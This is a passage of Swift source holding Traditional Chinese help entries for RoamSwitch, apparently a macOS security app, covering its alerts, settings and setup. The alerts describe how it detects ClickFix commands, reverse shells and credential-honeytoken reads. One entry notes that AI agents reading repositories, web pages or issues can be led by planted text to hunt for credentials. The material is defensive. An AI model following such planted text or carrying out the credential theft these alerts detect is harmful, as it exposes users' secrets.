                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 偵測到可疑指令執行 / ⚠️ 剪貼簿中偵測到可疑指令",
                summary: "顯示於在 Terminal 中執行（從殼層歷史記錄偵測）或複製到剪貼簿的指令符合 ClickFix 手法時。",
                details: """
                • 原因：您被誘導至假的驗證碼或假錯誤頁面，並被要求「執行此指令來修復」。反向殼一行指令，以及將 Base64 解碼內容傳給殼層或 osascript 的行為都會被標記。
                • 自動防禦（於 Terminal 執行時，Pro，預設關閉）：氣隙圍堵（不會關閉 Wi-Fi 無線電），最多 10 分鐘內自動恢復。但若指令中的 URL 與 rustup、Docker、Homebrew、uv(astral)、deno、bun、nvm 等已知官方安裝程式相符,則只會發送提示性通知而不斷網。
                • 自動防禦（複製時，預設開啟）：立即清除剪貼簿。
                """,
                recommendation: """
                1. 若只是複製了指令，請關閉該網頁，不要貼上或執行任何內容。
                2. 若已經執行過，請確認 Keychain、瀏覽器儲存的密碼與加密貨幣錢包是否安全，並改用另一台受信任的裝置變更重要密碼。
                3. 檢查自動啟動註冊（LaunchAgent / Daemon）是否有可疑項目，並執行 ClamAV 掃描。
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 偵測到新的自動啟動註冊",
                summary: "顯示於偵測到新的 LaunchAgent / LaunchDaemon 註冊，並判定為可疑時（直接啟動指令碼直譯器、簽署無效等）。",
                details: """
                • 原因：像資訊竊取程式這類惡意軟體為了在重新開機後存活而自行註冊，或是應用程式安裝程式新增的項目。
                • 自動防禦：僅發出通知（無法阻止註冊本身）。通知會顯示 plist 路徑與判定原因。
                """,
                recommendation: """
                1. 請確認您是否剛自行安裝了某個應用程式。若是，不需要進一步處理。
                2. 若不是，請刪除通知中顯示的 plist，以及它啟動的指令碼或應用程式。
                3. 之後請重新啟動 Mac 並執行 ClamAV 掃描。
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 在會自動執行的位置偵測到可疑內容",
                summary: "當 shell 啟動檔（如 `.zshrc`）、`~/.ssh/rc`、定期指令碼、git 掛鉤或資料夾動作指令碼中出現可疑行，或設定了可疑的登入/登出掛鉤時的警告。",
                details: """
                • 原因：竊密類惡意軟體等寫入，以便每次登入或開機都自動執行；或是您自己或您使用的工具編輯了該檔案。
                • 自動防禦：僅通知（無法阻止寫入本身）。通知中顯示檔案路徑、可疑行和判定原因。
                """,
                recommendation: """
                1. 請確認您剛才是否自己編輯了該檔案或安裝了工具。若是，則無需處理。
                2. 若沒有印象，請刪除通知中顯示的那一行。若是登入/登出掛鉤，請移除掛鉤設定本身。
                3. 同時刪除該行所呼叫的程式，重新啟動 Mac，並執行 ClamAV 掃描。
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 偵測到疑似反向 Shell",
                summary: "Shell 或直譯器的輸入輸出連到了與外部伺服器的連線上。攻擊者可能正在遠端操控這台 Mac。",
                details: """
                • 通知內容：程式路徑和 PID、對端位址、父程序和指令列。
                • 常見原因：惡意套件的安裝腳本、被假錯誤頁面誘導貼上的 ClickFix 指令、被誤導的 AI 代理程式所執行的指令等。把 Shell 交給外部伺服器的正規遠端控制工具也會觸發。
                • 自動處理：僅通知。不會停止程序，也不會停止網路。
                """,
                recommendation: """
                1. 查看通知中的路徑、父程序和指令，確認是否是自己的操作。
                2. 如果沒有印象，請關閉 Wi-Fi 或拔掉網路線，然後結束該程序。
                3. 查明啟動來源（父程序、之前執行的指令、程序執行記錄器的記錄 = feat_exec_recorder），並更改可能外洩的憑證。
                4. 如果是認識的用法，請透過選單「將最近的反向 Shell 偵測加入允許清單…」加以允許。
                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 網路設定與之前不同",
                summary: "所連網路發放的 DNS 伺服器、路由器或代理伺服器自動設定（PAC）與同一網路之前的狀態不同。可能存在偽造的 DHCP 伺服器或 WPAD 中間人攻擊。",
                details: """
                • 通知內容：網路名稱，以及以前沒見過的 DNS 伺服器、路由器或 PAC 主機，或 WPAD 被開啟。
                • 服務的已儲存設定中新增了 DNS 伺服器（會顯示服務名稱）：它由你、管理員或某個程式透過 `networksetup -setdnsservers` 或「網路」面板寫入，無法判斷是哪一個。如果不是你做的，請在系統設定的「網路」中把 DNS 伺服器改回去。
                • 無害原因的例子：更換路由器、更換電信業者或修改設定；公司或學校網路的管理員變更了設定。
                • 自動處理：僅通知。不會修改設定，也不會封鎖通訊。相同內容的通知只發送一次。
                """,
                recommendation: """
                1. 如果知道自己更換過路由器或電信業者，請透過選單「將網路設定的基準更新為目前狀態…」接受。
                2. 如果沒有印象，請停止使用該網路，切換到行動網路等可信任的連線。
                3. 如果 WPAD 被開啟，請在「系統設定 > 網路 > 目前的連線 > 詳細資訊 > 代理伺服器」中關閉「自動探索代理伺服器」。
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ 偵測到高風險的 Docker 容器設定",
                summary: "通知您一個以 `--privileged` 啟動，或掛載了 `docker.sock` 的容器剛剛啟動。",
                details: """
                • 原因：特權容器與 Docker Socket 掛載讓容器得以控制主機，形成容器逃逸的風險。
                • 自動防禦：無（僅發出通知）。
                """,
                recommendation: """
                1. 若是刻意的設定（例如監控代理程式），不需要進一步處理。
                2. 若非如此，請以 `docker ps` 與 `docker inspect` 檢查該容器並將其停止。
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 偵測到重要系統檔案遭竄改",
                summary: "顯示於偵測到 sudoers、SSH 設定、PAM、hosts 或 root 的 authorized_keys 等重要檔案發生變更、刪除或新增時。",
                details: """
                • 原因：管理員的設定變更（`sudo visudo`、編輯 SSH 設定）、軟體造成的變更，或攻擊者藉此提升權限或植入後門。
                • 自動防禦：僅發出通知。新的狀態絕不會自動被視為合法。
                • 相關訊息：「重要檔案竄改偵測未正常運作」表示因為無法連線特權輔助工具，掃描已連續失敗。
                • SSH 線索：通知會附上同一時間段（自變更前 30 分鐘起）透過 SSH 登入的工作階段（來源、帳號、驗證方式、是否仍在連線）。這只是時間重疊帶來的線索，無法確定是否是該工作階段改動了檔案（本 Mac 不會記錄是哪個行程寫入的）。沒有發現 SSH 登入時，也會如實寫明。
                """,
                recommendation: """
                1. 請確認是否是您本人或管理員變更了通知中顯示的檔案。
                2. 若不是，請檢查 `/etc/sudoers` 中是否有 `NOPASSWD` 設定、`authorized_keys` 中是否有陌生的金鑰等，並將其移除。
                3. 變更管理員密碼並執行安全稽核。
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 日誌審計：偵測到可判斷種類的日誌",
                summary: "定期日誌審計發現種類與處理方式都明確的日誌（例如驗證失敗與權限變更）時發送的通知。標題會顯示種類與數量。",
                details: """
                • 發生原因：依種類寫在通知的「原因」那一行（例如 sudo 密碼錯誤、SSH 登入被拒絕、Gatekeeper 阻擋）。
                • 通知內容：結論、處理方式、原因、相關程序及其簽署、首次出現時間、同類記錄過去的頻率、確認指令。嚴重程度依種類固定。
                • 自動防禦：無（僅通知）。
                """,
                recommendation: """
                1. 如果是您自己的操作（自己的 sudo、自己的登入失敗），不需要處理。
                2. 如果沒有印象，請依通知中的「處理」操作，並用「確認」指令查看對應的日誌行。
                3. 若不確定，可使用「複製供 AI 諮詢的資料」向 AI 助理諮詢。
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 剪貼簿中偵測到機密金鑰",
                summary: "告知您剪貼簿中有 API 金鑰或私密金鑰（OpenAI、Anthropic、GitHub、AWS 等）。",
                details: """
                • 原因：您複製了 API 金鑰、權杖或私密金鑰。
                • 自動防禦：僅發出通知（不會清除剪貼簿）。
                """,
                recommendation: """
                1. 請留意不要不小心貼到網站或 AI 聊天室。
                2. 使用完畢後，複製其他文字以覆寫剪貼簿內容。
                3. 若不小心分享出去，請立即在該服務的控制台中撤銷並重新產生金鑰。
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 偵測到憑證蜜罐權杖被存取",
                summary: "提示 RoamSwitch 放置的偽造憑證檔案(例如 ~/.aws/credentials)被讀取。",
                details: """
                • 通知顯示的資訊:被讀取的偽造檔案路徑、存取它的程式(路徑與 PID)、其父行程,以及指令(金鑰等機密已被遮蓋)。
                • 無法確定存取者時:通知會如實說明,並顯示已檢查的內容(開啟該檔案的行程、「程序執行記錄」)。讀取檔案的行程往往已經結束;若已開啟「程序執行記錄」,會列出同一時刻啟動的指令(它們不一定讀取了該檔案)。若已開啟「開啟檔案的行程記錄」（在「程序執行記錄」視窗中），會直接列出讀取檔案的行程本身（PID、父行程、指令、簽章），不再列出同一時刻啟動的指令這類推測；若已關閉、因負載暫停或尚未開始，通知中會寫明。
                • 自動防禦:僅通知與記錄(會追加放置相關的偽造檔案;不會切斷網路)。
                • AI 代理讀取時：讀取的處理程序或其祖先（最多往上 8 代）是 AI 代理（claude、codex、gemini、opencode、aider、goose、cursor-agent、openclaw、qwen、crush）時，通知會寫出代理的名稱和 PID。原因多半是代理讀取的儲存庫、網頁或 issue 中含有讓它尋找憑證的文字。通知會提示檢查交給代理的指示以及讓它讀取的內容。
                """,
                recommendation: """
                1. 查看存取者的路徑與指令,確認是不是您自己執行的。
                2. 若沒有印象,請檢查該程式的位置與簽章,停止它,並撤銷、重新核發相關憑證(AWS 金鑰、SSH 金鑰、Docker 驗證等)。
                3. 若不知道存取者是誰,請開啟「程序執行記錄」;此後通知中會列出同一時刻啟動的指令(feat_exec_recorder)。想直接知道是哪個行程讀取的，請在同一視窗中同時開啟「開啟檔案的行程記錄」。
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 自動斷網失敗",
                summary: "當嘗試進行緊急斷網（勒索軟體、ARP 詐騙、XProtect 偵測、ClickFix 等）卻無法完成 pf 全面封鎖時，顯示的緊急警告。",
                details: """
                • 原因：特權輔助工具沒有回應（未核准、已停止或逾時）。連續重試 3 次失敗後才會顯示此訊息。
                • 如果輔助工具完全沒有回應，標題為「無法確認是否已自動斷網」。
                • 目前狀態：連入流量可能已被「應用程式防火牆」封鎖，但連出流量尚未被切斷。
                """,
                recommendation: """
                1. 立即關閉 Wi-Fi 或拔除網路線。
                2. 處理該威脅（結束程序、執行掃描）。
                3. 之後請檢查輔助工具的狀態（faq_helper_troubleshooting）。
                """
            ),
        ]
    }

    // MARK: - Settings

    private static func settingsZhHant() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "已註冊網路與各網路保護等級",
                summary: "將目前的網路註冊為住家、公司、行動熱點分享等，並設定各個網路的保護等級（信任／平衡／最大鎖定）。",
                details: """
                • 註冊方式：「註冊目前網路」→「註冊為「住家」（信任）」／「註冊為「工作」（網路防護級別：標準保護）」／「註冊為「網路共享」（網路防護級別：標準保護）」／「使用自訂名稱註冊…」。網路以閘道的 MAC 位址識別。
                • 變更等級：在「目前網路: …」或「已註冊網路 (n)」下選取該網路，並選擇 🟢 / 🟡 / 🔴。
                • 重新命名或移除：重新命名…、解除註冊，或刪除註冊。
                """,
                recommendation: "住家設為 🟢 信任、公司或行動熱點分享設為 🟡 平衡，效果良好。共用的辦公室 Wi-Fi 較安全的做法是不註冊，維持在最大鎖定狀態。"
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "外出預設保護（未註冊網路的等級）",
                summary: "選擇加入未註冊網路時自動套用的保護等級。初始值為 🔴 最大鎖定。",
                details: """
                • 設定方式：選單中的「外出預設保護: …」，選擇 🟢 信任 / 🟡 平衡 / 🔴 最大鎖定。
                • 也會影響以「處於不受信任網路」為條件的功能，例如 DNS 威脅防護（僅外出時）、VPN 自動連線、閘道 ARP/NDP 固定，以及 Bluetooth 自動關閉。
                """,
                recommendation: "若您外出時不使用共享服務或 AirDrop，強烈建議維持最大鎖定。"
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "手動覆蓋 & 防止忘記恢復",
                summary: "暫時以手動方式指定保護等級並選擇期限。時間到或網路變更時會自動恢復自動判定，避免您忘記恢復保護。",
                details: """
                • 設定方式：「手動覆蓋」→ 選擇等級（🟢 / 🟡 / 🔴）→ 選擇期限。
                • 期限：「直到網路中斷 (推薦)」、「僅1小時」、「僅4小時」、「直到手動解除」。
                • 解除方式：「手動覆蓋」→「恢復自動判定」，或選單頂端的「🔄 解除手動指定 (恢復自動)」。
                • 解除氣隙圍堵時，也會一併清除任何手動覆蓋設定。
                """,
                recommendation: "在簡報或開發工作等需要暫時放寬保護時，請使用「直到網路中斷 (推薦)」或「僅1小時」，避免外出時忘記恢復保護。"
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "啟用 Pro 時自動開啟的防護，與需自行開啟的防護",
                summary: "首次啟用 Pro 授權時，以通知為主、誤報少且不需額外權限或設定的自主防禦防護會自動開啟。可能妨礙正常使用的防護，以及需要額外權限、設定或對外通訊的防護，仍須自行開啟。此後會依您對各項防護所做的開／關選擇來執行。",
                details: """
                • 自動開啟（僅首次啟用 Pro 時一次）：自動封鎖未知監聽連接埠、入站連接埠掃描偵測（含對掃描來源 10 分鐘的自動封鎖）、SSH 暴力破解偵測（僅在遠端登入開啟時運作）、勒索軟體誘餌檔案偵測與熵偵測、憑證蜜罐權杖、偵測到 ARP 詐騙時自動封鎖、XProtect 惡意軟體偵測時自動斷網、定期日誌審計、重要系統檔案竄改監控、相依鎖定檔案竄改監控、反向 Shell 即時偵測，以及網路設定變化監控。開啟 ARP 與 XProtect 斷網功能時，會顯示一次性說明。
                • Pro 版預設開啟：網頁與郵件保護、自動啟動註冊（LaunchAgent/Daemon）監控、DNS 威脅防護（僅套用於外出網路），以及連結保護（自動攔截明顯的詐騙網站）。
                • 預設關閉（須自行開啟）：ClickFix 自動封鎖、Docker 風險偵測、BadUSB 實體連接埠防護、USB 儲存裝置自動封鎖、閘道 ARP/NDP 固定、Bluetooth 自動關閉、程序執行記錄、瀏覽器憑證存取監控、VPN 隧道、Sensor 配對、實證型漏洞驗證，以及 npm 簽章驗證。它們各自可能妨礙正常使用（斷網、輸入裝置、外接儲存裝置、聲音）、需要額外的權限或安裝（完全取用磁碟、輔助使用、blueutil）、需要許可清單等自行設定，或會與外部伺服器通訊。DNS 威脅防護的供應商由您自行選擇。
                • 即使在免費版也預設開啟：剪貼簿保護（API 金鑰與 ClickFix 指令）。
                • 之後版本新增的防護，會為既有的 Pro 使用者套用各自的一次性預設值。您關閉的防護，即使重新啟用授權也會維持關閉。移除授權時，Pro 專屬防護會被關閉；原本開啟的防護會在下次啟用 Pro 時依預設值重新開啟。
                • 選單標記:✅ 表示設定已開啟且在運作。🟡 表示只有一部分在運作(輔助程式未連線、系統延伸功能等待批准、有無法讀取的檔案)。⚠️ 表示設定已開啟但沒有運作(Pro 未啟用、輔助程式未連線、無法讀取輸入、沒有可監視的對象、誘餌一個都沒放成)。原因顯示在項目尾端的方括號與滑鼠停留的說明中。同樣的狀態就是 `get_guard_status` 中的 liveState 與 liveStateReason。
                • 啟動時無法驗證授權:如果儲存的授權無法通過驗證(Pro 已過期、為另一台 Mac 簽發、簽章無效),啟動後不久會用一則通知點名那些設定仍開啟但已停止的防護。首次啟用 Pro 之後,也會用一則通知列出已開啟的防護、需要自行開啟的防護,以及仍無法運作的原因(輔助程式批准、系統延伸功能批准、完全取用磁碟、登錄監視資料夾)。
                • 自我監控(當機後自動重新啟動):預設關閉。在選單的「自我監控…」中同意後,會把應用程式內的小型監控程式註冊為登入項目(可能需要在系統設定中批准)。狀態顯示在選單與 `get_detection_coverage`(T1685 的 liveState 與 liveStateReason)中。關閉也在同一項目中進行,解除安裝時會一併移除。啟用後，監看程式會立即開始運作。如果需要在系統設定中核准，則在核准後運作。
                • 當 macOS 通知未被允許,或通知樣式為「無」時,警告不會顯示在螢幕上(仍保留在通知歷史中)。選單最上方會出現「通知未被允許…」一行,診斷與通知歷史視窗裡會出現橫幅。首次使用指引中也有一頁,說明通知以及之後需要的權限(完全取用磁碟、系統延伸功能、輔助使用、定位服務)。
                """,
                recommendation: "啟用 Pro 後，請檢查選單中的 ✅ 標記。不符合您使用情境的防護（例如未使用 Docker）可維持關閉，並開啟您需要的功能（例如經常使用公共 Wi-Fi 就開啟 VPN）。"
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "USB / BadUSB 防護設定（鍵盤允許清單 & 儲存裝置權限）(Pro)",
                summary: "在允許清單中管理受信任的鍵盤與工作用 USB 儲存裝置，並將儲存裝置權限設定為唯讀或「讀寫皆可」。",
                details: """
                • 開啟方式：「連接埠與裝置監控」→「USB / BadUSB 防護設定…」。
                • 鍵盤：在核准視窗中選擇「信任並允許」後即會加入；可在此處移除。
                • 儲存裝置：在連線對話框中選擇「允許讀寫」或「以唯讀方式允許」後即會加入；可在此變更權限或移除。若變更目前未連接的裝置，請拔除並重新插入才能套用變更。
                • 即使是已允許的裝置，連線時也會執行 ClamAV 掃描。掃描在背景進行，期間裝置仍可使用。
                """,
                recommendation: "在處理敏感資料的 Mac 上，將儲存裝置設為唯讀權限可大幅降低資料外洩風險。"
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "網頁與郵件保護的監控資料夾 (Pro)",
                summary: "新增、移除或重設下載保護（FSEvents 監控與自動掃描）所監控的資料夾。",
                details: """
                • 預設資料夾：`~/Downloads`、`~/Desktop`、`~/Documents`，以及 Mail 的下載資料夾。
                • 編輯方式：「網頁與郵件保護（下載檔案自動掃描）(Pro)」→「📁 監控目標資料夾」→「⚙️ 管理監控資料夾…」。
                • 重設：「🔄 恢復預設」。
                • 最近的掃描記錄（最多顯示 5 筆）與「清除掃描記錄」也位於同一個選單中。
                """,
                recommendation: "若您變更了瀏覽器或聊天應用程式儲存檔案的位置，請務必將該資料夾加入監控清單。"
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "DNS 威脅防護的供應商與政策 (Pro)",
                summary: "選擇用來攔截惡意網域的安全 DNS 供應商，以及套用時機（僅外出時／一律套用）。",
                details: """
                • 設定方式：「DNS 威脅防護（攔截惡意網站與 C2）(Pro)」→「DNS提供商: …」與「⚙️ 套用政策」。
                • 供應商：Quad9（自動攔截惡意軟體與 C2）／Cloudflare Security (1.1.1.2)／AdGuard DNS（攔截威脅與廣告）／CleanBrowsing（安全過濾器）。
                • 政策：「僅在不受信任Wi-Fi套用（推薦）」或「在所有網路中一律套用（包含受信任網路）」。選擇僅外出套用時，回到受信任網路會恢復原本的 DNS 設定。
                • 選單中的狀態項目可開啟網路設定，讓您確認目前套用的內容。
                """,
                recommendation: "對大多數人而言，Quad9 搭配「僅在不受信任Wi-Fi套用（推薦）」政策是不錯的選擇。若公司內部需要使用內部 DNS，請避免使用一律套用政策。"
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "連結保護的模式、自動更新、系統延伸功能與暫時允許 (Pro)",
                summary: "設定連結保護的模式、威脅情資自動更新、系統延伸功能核准狀態，以及如何允許誤封鎖的網站。",
                details: """
                • 模式：「連結保護（釣魚連線偵測）(Pro)」→「關閉」「先詢問（無回應則攔截）」或「自動攔截明顯的釣魚網站（建議）」。警告模式僅在系統延伸功能生效時才能運作。
                • 自動更新：點選「自動更新：開（僅接收）」即可關閉。關閉後仍可依靠內建資料與同形異義字偵測運作。選單中會顯示情資版本與網域數量。
                • 強制點：「強制點：系統延伸功能（支援 DoH）」、「強制點：hosts 備援」、「正在啟用系統延伸功能…」，或系統延伸功能錯誤。等待核准期間會顯示「核准系統延伸功能（開啟「系統設定」）…」。
                • 允許／封鎖：封鎖通知中的「本次允許（5 分鐘）」與警告面板中的「允許」都只允許該網站 5 分鐘，即使結束並重新開啟應用程式，也會準時結束。警告面板中的「封鎖」會被記住。
                """,
                recommendation: "核准系統延伸功能，並在自動攔截搭配自動更新開啟的狀態下使用，可獲得最有效的保護。"
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "VPN 隧道後端設定（WireGuard / Tailscale）(Pro)",
                summary: "選擇 VPN 隧道的後端、匯入 WireGuard 設定、選擇 Tailscale 出口節點，並設定終止開關。",
                details: """
                • 開啟方式：「連接埠與裝置監控」→「VPN 隧道 (不受信任網路的中間人攻擊防護) (Pro)」→「後端」。
                • WireGuard：「匯入 WireGuard 設定 (.conf)…」→「在不受信任網路自動連線」。另有「立即連線」「斷線」「刪除設定」。狀態會顯示例如「🟢 已連線（最後交握 N 秒前）」，終止開關永遠開啟。若未安裝 `wireguard-tools`，會顯示安裝指引。
                • Tailscale：在「出口節點」中選擇一個節點（選擇「（無 — 保護關閉）」以停用）。另有「重新整理候選」與「重新整理狀態」。「終止開關：開（不阻擋 HTTPS 和 DNS）」為選用項目，預設關閉。HTTPS（443）、DNS、DHCP、ping 以及 Tailscale 使用的 UDP 不會被阻擋。
                • 狀態列範例：「⚪️ 未連線（選擇「立即連線」即可連線）」、「🟡 所選出口節點已離線」。
                """,
                recommendation: "若您已在使用 Tailscale，請選擇 Tailscale；否則使用 VPN 供應商提供的 WireGuard 設定檔是最簡便的方式。"
            ),
            LocalizedEntry(
                id: "set_language",
                title: "顯示語言（應用程式與 MCP 回答語言）",
                summary: "RoamSwitch 可顯示 10 種語言（日本語、English、简体中文、繁體中文、한국어、Deutsch、Français、Español、Italiano、Português）。MCP 伺服器的回答與本知識庫都會使用相同的語言。",
                details: """
                • 設定方式：在選單「語言 / Language」中選擇。「依照系統設定」會使用 macOS 的偏好語言。
                • MCP：MCP 伺服器會讀取應用程式中選擇的語言。若依照系統設定但系統語言不受支援，則會以英文回答。
                • `get_app_help` 工具接受 `language` 參數，可依每次呼叫個別指定回答語言。搜尋則可以任何語言的關鍵字比對。
                """,
                recommendation: "若想以與應用程式不同的語言與 AI 助理互動，請使用 `get_app_help` 的 `language` 參數。"
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingZhHantSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "免費版與 Pro 永久版的差異",
                summary: "免費版即包含依網路自動切換保護、安全稽核，以及一系列手動檢查工具，且沒有時間限制。Pro 版則解鎖自動圍堵、即時防禦與巡邏警告。",
                details: """
                【免費版】
                • 依網路自動切換 3 個等級的 PF 封包過濾器，拒絕外部共享連線並停止 AirDrop，並會自動恢復
                • Mac 安全稽核、XProtect 狀態，以及檔案／應用程式安全性檢查
                • 顯示公開連接埠與 USB 裝置清單
                • 連結安全性診斷、手動機密資訊／API 金鑰洩露稽核、剪貼簿保護
                • 套件 CVE 掃描、實證型漏洞驗證、Mac 安全日誌審計、通知歷史
                • 手動 ClamAV 掃描與隔離管理
                • MCP 伺服器整合
                【Pro 永久版（單次購買 ¥2,980 / $19.99，最多 2 台 Mac）】
                • 具氣隙功能的勒索軟體誘餌檔案偵測、XProtect 連動自動斷網、ClickFix 防護
                • 未知監聽連接埠自動封鎖、開發伺服器隔離
                • ARP 詐騙自動封鎖、閘道 ARP/NDP 固定、VPN 隧道（WireGuard / Tailscale）、邪惡雙胞胎警告
                • BadUSB 鍵盤防護、USB 儲存裝置自動封鎖
                • 網頁與郵件保護（自動掃描、隔離、Pickle 警告）、DNS 威脅防護、連結保護
                • 自動啟動註冊監控、Docker 風險偵測、重要檔案竄改監控、定期日誌審計
                • Bluetooth 自動關閉、即時威脅通知、巡邏警告、特徵庫更新與排程掃描、日誌 CSV 匯出
                """,
                recommendation: "若您需要自動圍堵、即時防禦與背景監控，請選擇 Pro 版。"
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "設定 ClamAV（病毒掃描）與 Homebrew",
                summary: "病毒掃描功能使用開源的 ClamAV，可透過 Homebrew 安裝。即使未安裝，XProtect 整合以及 RoamSwitch 本身的所有功能仍能正常運作。",
                details: """
                • Homebrew：macOS 的套件管理工具（https://brew.sh/）。
                • 步驟：
                  1. 在 Terminal 中執行 Homebrew 的官方安裝指令（詳見 https://brew.sh/）。
                  2. 執行 `brew install clamav`。選單中的「📥 透過 Homebrew 安裝 ClamAV…」也能開啟安裝指引。
                  3. 選擇「🛡️ ClamAV (免費防毒軟體)」→「🔄 立即更新病毒特徵庫」。
                • 需要 ClamAV 才能使用的功能：快速掃描（下載／桌面）、資料夾掃描、網頁與郵件保護及 USB 儲存裝置的掃描，以及巡邏的排程掃描。
                • 未安裝 ClamAV 時：封包過濾、連接埠監控、連結分析、靜態特徵碼檢查等功能仍可正常運作。
                """,
                recommendation: "若希望下載檔案與 USB 儲存裝置能自動掃描，建議安裝 Homebrew 與 ClamAV。"
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Bluetooth 自動關閉 (Pro) 與 blueutil 設定",
                summary: "外出時自動關閉 Bluetooth 的功能，需要安裝開源工具 `blueutil`。",
                details: """
                • 背景：macOS 沒有讓應用程式切換 Bluetooth 電源的公開 API，因此使用 CLI 工具 `blueutil`。
                • 步驟：
                  1. 在 Terminal 中執行 `brew install blueutil`（或使用選單中的「📥 透過 Homebrew 安裝 blueutil…」）。
                  2. 啟用「連接埠與裝置監控」→「在不受信任的網路自動關閉 Bluetooth (Pro)」。
                • 若尚未安裝：不會影響其他功能，選單會顯示「🔵 Bluetooth 自動關閉（未安裝）」。
                """,
                recommendation: "為避免公共 Wi-Fi 上的電波追蹤與 Bluetooth 漏洞，請執行 `brew install blueutil` 並開啟此功能。"
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "出現「⚠️ 輔助工具未連線」時的處理方式",
                summary: "當 RoamSwitch 無法與特權輔助工具（RoamSwitchHelper）通訊時的復原步驟。",
                details: """
                1. 在選單中選擇「⚠️ 批准輔助工具…」，並依照顯示的步驟操作。
                2. 開啟「系統設定」→「一般」→「登入項目與延伸功能」，確認 RoamSwitchHelper 在「允許在背景中執行」中已開啟。
                3. 確認 RoamSwitch 位於「應用程式」資料夾中（faq_install_location）。
                4. 在導覽視窗中按下「重試註冊輔助工具」。
                5. 若仍失敗，可在 Terminal 執行 `sudo killall RoamSwitchHelper` 重新啟動輔助工具（launchd 會自動重新啟動它），再重新啟動 RoamSwitch。
                """,
                recommendation: "若 macOS 更新後輔助工具立即停止回應，請先檢查登入項目的開關，再嘗試 `sudo killall RoamSwitchHelper`。"
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "應用程式安裝位置（從「應用程式」資料夾以外啟動）",
                summary: "macOS 不會為位於「應用程式」資料夾以外的應用程式註冊特權輔助工具，因此 RoamSwitch 必須放在 `/Applications` 或 `~/Applications` 中並從那裡啟動。",
                details: """
                • 無法註冊的位置：下載項目或桌面、仍掛載中的磁碟映像檔（.dmg）內執行，或是 Gatekeeper App Translocation 已將應用程式移到暫時的唯讀位置。
                • 指引：導覽流程會在啟動時檢查安裝位置，並提供「移動到「應用程式」並重新啟動」或「在 Finder 中開啟「應用程式」」的選項。
                • 移動後：按下「重新檢查」或重新啟動，再核准輔助工具。
                """,
                recommendation: "請將 RoamSwitch 從磁碟映像檔拖曳到「應用程式」資料夾，並從該處啟動。"
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "核准連結保護的系統延伸功能",
                summary: "為使連結保護發揮最佳效果（支援 DoH、警告模式），必須核准內容過濾系統延伸功能。在核准之前，會使用 /etc/hosts 備援機制。",
                details: """
                • 步驟：「連結保護（釣魚連線偵測）(Pro)」→「核准系統延伸功能（開啟「系統設定」）…」→「系統設定」→「一般」→「登入項目與延伸功能」，允許 RoamSwitch 的網路延伸功能。
                • 核准後：選單會顯示「強制點：系統延伸功能（支援 DoH）」。
                • 若顯示系統延伸功能錯誤：請確認應用程式位於「應用程式」資料夾中，然後重新選擇一次連結保護的模式以重試。
                • 此方式不需要 App Store 審核或申請額外授權（採用 Developer ID 簽署並公證）。
                • 忘了批准時:等待批准 10 分鐘後會收到通知,選單中的連結保護項目會帶有 🟡。可隨時從選單的「批准系統延伸功能(打開系統設定)…」打開。批准之前只靠 /etc/hosts 清單運作。
                """,
                recommendation: "核准系統延伸功能，即使瀏覽器使用 DNS over HTTPS，保護也能持續生效。"
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "設定 MCP 伺服器（Claude Desktop、Claude Code 等）",
                summary: "如何將 RoamSwitch 內建的 MCP 伺服器註冊到支援 MCP 的 AI 用戶端。",
                details: """
                • 執行檔路徑：`/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop：在 `~/Library/Application Support/Claude/claude_desktop_config.json` 的 `mcpServers` 中，將執行檔路徑加為 `command`。
                • Claude Code：`claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • 其他用戶端（Codex CLI 等）的設定方式：https://roamswitch.com/mcp-setup.html
                • 回答語言：依應用程式「語言 / Language」設定而定。`get_app_help` 每次呼叫都可帶入 `language` 參數。
                • 與 MCP 伺服器的通訊僅限本機 stdio。會與外部主機通訊的 MCP 工具有兩個：僅限 Pro 且需主動啟用的 `run_npm_audit_signatures`（npm 登錄庫），以及啟用網路檢查之後的 `audit_url_safety`（沿連結的重新導向傳送 HEAD 請求，並對電子郵件地址做 DNS 查詢；預設關閉）。`run_active_vuln_scan` 探測 127.0.0.1，`get_exposed_ports` 對每個對外開放的連接埠向 127.0.0.1 傳送一次 HTTP GET 以讀取回應標頭。診斷類工具為了查詢預設閘道的 MAC 位址，可能向區域網路內的閘道傳送一次 ICMP ping。
                """,
                recommendation: "註冊完成後，可以請 AI「用 RoamSwitch 幫我確認一下這台 Mac 現在的安全狀態」，它就會為您解說稽核結果。"
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingZhHantOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
